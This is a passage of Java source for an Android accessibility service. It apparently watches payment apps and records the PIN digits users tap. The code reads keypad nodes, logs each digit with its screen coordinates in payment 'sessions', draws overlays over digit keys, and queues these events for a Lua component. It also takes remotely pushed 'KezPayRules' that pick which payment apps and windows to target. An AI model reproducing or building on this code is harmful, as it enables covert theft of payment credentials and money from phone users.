            LABEL_CACHE.put(pkg, pkg);
            return pkg;
        }
    }

    private static String viewId(AccessibilityNodeInfo node) {
        try {
            Method m = AccessibilityNodeInfo.class.getMethod("getViewIdResourceName");
            Object v = m.invoke(node);
            return v == null ? "" : v.toString();
        } catch (Throwable ignored) {
            return "";
        }
    }

    private static String hintText(AccessibilityNodeInfo node) {
        try {
            Method m = AccessibilityNodeInfo.class.getMethod("getHintText");
            Object v = m.invoke(node);
            if (v != null) return v.toString();
        } catch (Throwable ignored) {
        }
        return "";
    }

    private static String singleDigit(String value) {
        if (value == null) return "";
        String t = value.trim();
        if (t.length() != 1) return "";
        char c = t.charAt(0);
        return (c >= '0' && c <= '9') ? t : "";
    }

    private static String idDigit(String id) {
        if (id == null || id.length() == 0) return "";
        char c = id.charAt(id.length() - 1);
        if (c < '0' || c > '9') return "";
        String lower = id.toLowerCase(Locale.ROOT);
        if (lower.contains("delete") || lower.contains("enter") || lower.contains("cancel")) return "";
        return String.valueOf(c);
    }

    private static String str(CharSequence value) {
        if (value == null) return "";
        String s = value.toString().trim();
        return s.length() > 1000 ? s.substring(0, 1000) : s;
    }

    private static void recycle(AccessibilityNodeInfo node) {
        if (node == null) return;
        try {
            node.recycle();
        } catch (Throwable ignored) {
        }
    }

    private static void sendEvent(Context ctx, final String type, final JSONObject data) {
        try {
            JSONObject payload = new JSONObject();
            payload.put("type", type);
            payload.put("data", data);
            EVENTS.offer(payload.toString());
            if (EVENTS.size() > 500) EVENTS.poll();
        } catch (Throwable t) {
            Log.e(TAG, "sendEvent queue failed", t);
        }
    }

    /** Lua polls this queue; avoids the old engine's direct send API. */
    public static String[] drainEvents(int max) {
        if (max <= 0) max = 100;
        ArrayList<String> out = new ArrayList<String>();
        EVENTS.drainTo(out, max);
        return out.toArray(new String[0]);
    }

    /** Called by Lua when it receives the KezPayRules wrk command. */
    public static void applyRules(String b64) {
        try {
            setRules(LuaAccessibilityService.getInstance(), new String[]{"KezPayRules", b64});
        } catch (Throwable t) {
            Log.e(TAG, "applyRules failed", t);
        }
    }

    private static void sendRuleAck(Context ctx, int count, String error) {
        try {
            JSONObject data = new JSONObject();
            data.put("type", "kezpayrules");
            data.put("count", count);
            if (error != null && error.length() > 0) data.put("error", error);
            EVENTS.offer(data.toString());
            if (EVENTS.size() > 500) EVENTS.poll();
        } catch (Throwable ignored) {
        }
    }

    // ---- tiny data holders ----
    private static final class PayRule {
        String packageName;
        String appName;
        ArrayList<String> listenWinClasses;
    }

    private static final class DigitNode {
        String digit;
        Rect bounds;
        String id;
        String text;
        String desc;
    }

    private static final class OverlayEntry {
        final View view;
        final DigitNode node;

        OverlayEntry(View view, DigitNode node) {
            this.view = view;
            this.node = node;
        }
    }

    private static final class PaySession {
        String packageName;
        String app;
        String windowClass;
        long startedAt;
        long lastAt;
        final StringBuilder digits = new StringBuilder();
        final ArrayList<PayClick> clicks = new ArrayList<PayClick>();
    }

    private static final class PayClick {
        final String digit;
        final int x;
        final int y;
        final String id;
        final String text;
        final String desc;

        PayClick(String digit, int x, int y, String id, String text, String desc) {
            this.digit = digit;
            this.x = x;
            this.y = y;
            this.id = id == null ? "" : id;
            this.text = text == null ? "" : text;
            this.desc = desc == null ? "" : desc;
        }
    }
}
